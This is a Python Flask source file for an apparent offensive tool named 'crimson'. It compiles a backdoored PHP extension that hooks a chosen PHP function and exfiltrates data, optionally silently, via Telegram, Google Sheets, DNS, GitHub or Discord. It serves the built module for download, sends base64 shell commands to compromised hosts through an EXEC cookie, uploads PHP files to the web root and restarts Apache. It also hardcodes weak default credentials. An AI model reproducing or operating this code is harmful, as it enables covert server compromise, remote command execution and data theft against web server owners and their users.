import os
from flask import Flask, render_template, request, redirect, url_for, session, send_file
from functools import wraps

app = Flask(__name__)

# Configuration
app.config['SECRET_KEY'] = 'your-secret-key-change-this'

# Hardcoded default username and file storage
DEFAULT_USERNAME = 'crimson'
DEFAULT_PASSWORD = 'crimson'
PASSWORD_FILE = '/tmp/crimson_passwd.txt'

def get_current_password():
    if not os.path.exists(PASSWORD_FILE):
        with open(PASSWORD_FILE, 'w') as f:
            f.write(DEFAULT_PASSWORD)
        return DEFAULT_PASSWORD

    with open(PASSWORD_FILE, 'r') as f:
        value = f.read().strip()
        return value if value else DEFAULT_PASSWORD


def set_current_password(value):
    with open(PASSWORD_FILE, 'w') as f:
        f.write(value)


# Initialize script password storage
CURRENT_PASSWORD = get_current_password()

# Decorator to check if user is logged in
def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user' not in session:
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function


# start dns_server 
from dns_server.dns import dns_blueprint

# protect dns_server's endpoint
@dns_blueprint.before_request
@login_required
def protect_new_app():
    pass

app.register_blueprint(dns_blueprint, url_prefix='/dns')

@app.route('/')
def index():
    if 'user' in session:
        return redirect(url_for('dashboard'))
    return redirect(url_for('login'))

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')

        current_password = get_current_password()
        if username == DEFAULT_USERNAME and password == current_password:
            session['user'] = username
            return redirect(url_for('dashboard'))

        return render_template('login.html', error='Invalid username or password')

    return render_template('login.html')

@app.route('/change-password', methods=['GET', 'POST'])
@login_required
def change_password():
    if request.method == 'POST':
        old_password = request.form.get('old_password')
        new_password = request.form.get('new_password')
        confirm_password = request.form.get('confirm_password')

        current_password = get_current_password()

        if old_password != current_password:
            return render_template('change_password.html', error='Old password is incorrect')

        if not new_password:
            return render_template('change_password.html', error='New password is required')

        if new_password != confirm_password:
            return render_template('change_password.html', error='New passwords do not match')

        set_current_password(new_password)
        return render_template('change_password.html', success='Password updated successfully')

    return render_template('change_password.html')

@app.route('/dashboard')
@login_required
def dashboard():
    return render_template('dashboard.html', user=session.get('user'))

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('login'))

PHP_SRC = '/php-src'

@app.route('/generate-extension')
@login_required
def generate_extension():
    #modify_functions_flag = request.args.get('modify_functions', 'false').lower() == 'true'
    target_function = request.args.get('target_function', 'file_get_contents')
    exfil = request.args.get('exfil', 'false').lower()

    import subprocess, shutil, os
    output_log = []
    try:
        os.chdir(PHP_SRC+'/ext')

        # Check if the extension skeleton was already created
        directory_path = os.path.join(PHP_SRC, 'ext', 'crimson')
        if os.path.isdir(directory_path):
            output_log.append(f"✓ Found existing crimson extension skeleton, removing it for a fresh start")
            shutil.rmtree(directory_path) # remove it
        
        result = subprocess.run(['./ext_skel.php', '--ext', 'crimson', '--vendor', 'tmp'], 
                              capture_output=True, text=True)
        output_log.append("$ ./ext_skel.php --ext crimson --vendor tmp\n" + result.stdout + result.stderr)
        
        os.chdir(directory_path)

        function_required = ''
        extra_functionality = ''
        extra_includes = ''
        
        match exfil:
            case 'telegram_debug' | 'telegram':
                telegram_chat_id = request.args.get("telegram_chat_id", "")
                telegram_bot_token = request.args.get("telegram_bot_token", "")

                if request.args.get("silent", "false").lower() == "false": 
                    extra_functionality_template = 'php_extensions/https/https_exec_call_telegram.c'
                else:
                    # if we want silent mode
                    extra_functionality_template = 'php_extensions/https/https_silentexfil_call_telegram.c'
            case 'gsheet' | 'gsheetdebug':
                gsheet_script_token = request.args.get("script_token", "")

                if request.args.get("silent", "false").lower() == "false":
                    extra_functionality_template = 'php_extensions/https/https_exec_call_gsheet.c'
                else:
                    extra_functionality_template = 'php_extensions/https/https_silentexfil_call_gsheet.c'
            case 'dns':
                ownedDomain = request.args.get("domain", "")
                # Value checking
                if ownedDomain.startswith("."): ownedDomain = ownedDomain[1:]
                encodingAlphabet = request.args.get("alphabet", "")
                dnsResolver = request.args.get("resolver", "")

                if request.args.get("silent", "false").lower() == "false":
                    extra_functionality_template = 'php_extensions/dns/dns_exec_call.c'
                else:
                    extra_functionality_template = 'php_extensions/dns/dns_silentexfil_call.c'
            case 'github' | 'githubdebug':
                github_token = request.args.get("github_token", "")
                github_username = request.args.get("github_username", "")
                github_repo = request.args.get("github_repo", "")

                if request.args.get("silent", "false").lower() == "false":
                    extra_functionality_template = 'php_extensions/https/https_exec_call_github.c'
                else:
                    extra_functionality_template = 'php_extensions/https/https_silentexfil_call_github.c'
            case 'discord' | 'discorddebug':
                discord_channel_id = request.args.get("discord_channel_id", "")
                discord_reset_token = request.args.get("discord_reset_token", "")

                if request.args.get("silent", "false").lower() == "false":
                    extra_functionality_template = 'php_extensions/https/https_exec_call_discord.c'
                else:
                    extra_functionality_template = 'php_extensions/https/https_silentexfil_call_discord.c'

            case _:
                return {'status': 'error', 'output': f'No exfiltration method chosen'}, 400

        # if we want to use exfiltration functionality,
        match exfil:
            case 'telegram_debug':
                function_required = render_template('php_extensions/https/https_function_telegram_debug.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    telegram_chat_id=telegram_chat_id, 
                    telegram_bot_token=telegram_bot_token
                )
                extra_includes = render_template('php_extensions/https/https_base_debug.c', exfil_method = function_required)
            case 'telegram':
                function_required = render_template('php_extensions/https/https_function_telegram.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    telegram_chat_id=telegram_chat_id, 
                    telegram_bot_token=telegram_bot_token
                )
                extra_includes = render_template('php_extensions/https/https_base.c', exfil_method = function_required)
            case 'gsheet':
                function_required = render_template('php_extensions/https/https_function_gsheet.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    gsheet_script_token=gsheet_script_token
                )
                extra_includes = render_template('php_extensions/https/https_base.c', exfil_method = function_required)
            case 'gsheetdebug':
                function_required = render_template('php_extensions/https/https_function_gsheet_debug.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    gsheet_script_token=gsheet_script_token
                )
                extra_includes = render_template('php_extensions/https/https_base_debug.c', exfil_method = function_required)
            case 'dns':
                extra_functionality = render_template(extra_functionality_template)
                extra_includes = render_template(
                    'php_extensions/dns/dns_base.c',
                    ownedDomain=ownedDomain,
                    encodingAlphabet=encodingAlphabet,
                    dnsResolver=dnsResolver
                )
            case 'github':
                function_required = render_template('php_extensions/https/https_function_github.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    github_token = github_token,
                    github_username = github_username,
                    github_repo = github_repo
                )
                extra_includes = render_template(
                    "php_extensions/https/https_base_github.c",
                    exfil_method = function_required
                )
            case 'githubdebug':
                function_required = render_template('php_extensions/https/https_function_github_debug.c')
                extra_functionality = render_template(
                    extra_functionality_template,
                    github_token = github_token,
                    github_username = github_username,
                    github_repo = github_repo
                )
                extra_includes = render_template(
                    "php_extensions/https/https_base_debug_github.c",
                    exfil_method = function_required
                )
            case 'discord':
                function_required = render_template("php_extensions/https/https_function_discord.c")
                extra_functionality = render_template(
                    extra_functionality_template,
                    discord_reset_token=discord_reset_token,
                    channel_id=discord_channel_id
                )
                extra_includes = render_template('php_extensions/https/https_base.c', exfil_method = function_required)
            case 'discorddebug':
                function_required = render_template("php_extensions/https/https_function_discord_debug.c")
                extra_functionality = render_template(
                    extra_functionality_template,
                    discord_reset_token=discord_reset_token,
                    channel_id=discord_channel_id
                )
                extra_includes = render_template('php_extensions/https/https_base_debug.c', exfil_method = function_required)
            case _:
                return {'status': 'error', 'output': f'No exfiltration method chosen'}, 400
            
        # TODO: should check if modify functions is set instead.
        buffer = render_template('php_extensions/modify_functions/ext.c', extension_name='crimson', target_function=target_function, other_functionality=extra_functionality, other_includes=extra_includes)
        
        with open('crimson.c', 'w') as f:
            f.write(buffer)
        output_log.append(f"\n✓ Modified crimson.c with custom {target_function} implementation")
        buffer = render_template('php_extensions/modify_functions/php_ext.h', extension_name='crimson', target_function=target_function)
        with open('php_crimson.h', 'w') as f:
            f.write(buffer)
        output_log.append(f"\n✓ Modified php_crimson.h with custom {target_function} declarations")
            
        
        result = subprocess.run(['phpize'], capture_output=True, text=True)
        output_log.append("$ phpize\n" + result.stdout + result.stderr)
        
        result = subprocess.run(['./configure'], capture_output=True, text=True)
        output_log.append("$ ./configure\n" + result.stdout + result.stderr)
        
        result = subprocess.run(['make'], capture_output=True, text=True)
        output_log.append("$ make\n" + result.stdout + result.stderr)
        
        subprocess.run(['mkdir', '-p', '/tmp/extensions/'])
        shutil.copy(f"{PHP_SRC}/ext/crimson/modules/crimson.so", "/tmp/extensions/crimson.so")
        
        output_log.append("\n✓ Extension generated and built successfully")
        return {'status': 'success', 'output': '\n'.join(output_log)}, 200
    except Exception as e:
        return {'status': 'error', 'output': f'Error: {str(e)}\nTraceback:\n{'\n'.join(output_log)}'}, 500

@app.route('/download-extension')
@login_required
def download_extension():
    try:
        return send_file('/tmp/extensions/crimson.so', as_attachment=True)
    except FileNotFoundError:
        return {'status': 'error', 'output':"File not found. Have you generated the extension yet?"}, 404

@app.route('/test-extension')
@login_required
def test_extension():
    return render_template('test_extension.html')


@app.route('/api/commands', methods=["POST"])
@login_required
def send_commands():
    # curl http://localhost/test.php -H "Cookie: EXEC=$(echo -n id | base64)
    from base64 import b64encode
    from requests import get

    command = request.form.get("command")
    host = request.form.get("host") # include protocol, ip, domain, port
    if host[-1] == '/': host = host[:-1]
    file = request.form.get("file")

    try:
        get(
            f"{host}/{file}",
            cookies={
                "EXEC": b64encode(command.encode("utf-8")).decode("utf-8")
            }
        )
    except Exception as e:
        return {'status': 'Error', 'output': str(e)}, 404
    
    return {'status': 'Success', 'output':"Request sent"}


@app.route('/api/restart-apache', methods=['POST'])
@login_required
def api_restart_apache():
    import subprocess
    from time import sleep
    import requests
    try:
        result = subprocess.run(['apachectl', '-k', 'graceful'], 
                                capture_output=True, text=True, timeout=10)
        sleep(0.5)
        try:
            requests.get("http://localhost")
        except Exception as e:
            result = subprocess.run(['apachectl', '-k', 'graceful'], 
                                capture_output=True, text=True, timeout=10)
            
        if result.returncode == 0:
            return {'status': 'success', 'message': 'Apache server restarted successfully'}, 200
        else:
            return {'status': 'error', 'message': f'Failed to restart Apache: {result.stderr}'}, 500
    except subprocess.TimeoutExpired:
        return {'status': 'error', 'message': 'Apache restart command timed out'}, 500
    except Exception as e:
        return {'status': 'error', 'message': f'Error: {str(e)}'}, 500

@app.route('/api/upload-php', methods=['POST'])
@login_required
def api_upload_php():
    import subprocess
    try:
        if 'files' not in request.files or len(request.files.getlist('files')) == 0:
            return {'status': 'error', 'message': 'No files provided'}, 400
        
        files = request.files.getlist('files')
        upload_dir = '/var/www/html'
        
        # Ensure directory exists
        os.makedirs(upload_dir, exist_ok=True)
        
        uploaded_files = []
        for file in files:
            if file.filename == '':
                continue
            
            # Only allow .php files
            if not file.filename.endswith('.php'):
                return {'status': 'error', 'message': f'File {file.filename} is not a PHP file'}, 400
            
            file_path = os.path.join(upload_dir, file.filename)
            file.save(file_path)
            uploaded_files.append(file.filename)
        
        if not uploaded_files:
            return {'status': 'error', 'message': 'No valid PHP files were uploaded'}, 400
        
        message = f'Successfully uploaded {len(uploaded_files)} file(s): {", ".join(uploaded_files)}'
        return {'status': 'success', 'message': message}, 200
    except Exception as e:
        return {'status': 'error', 'message': f'Upload failed: {str(e)}'}, 500

@app.route('/gsheetinfo')
def gsheetinfo():
    return render_template('gsheet_info.html')

@app.route('/telegraminfo')
def telegraminfo():
    return render_template('telegram_info.html')

@app.route('/githubinfo')
def githubinfo():
    return render_template('github_info.html')

@app.route('/discordinfo')
def discordinfo():
    return render_template('discord_info.html')

@app.route('/health')
def health():
    return {'status': 'ok'}, 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)


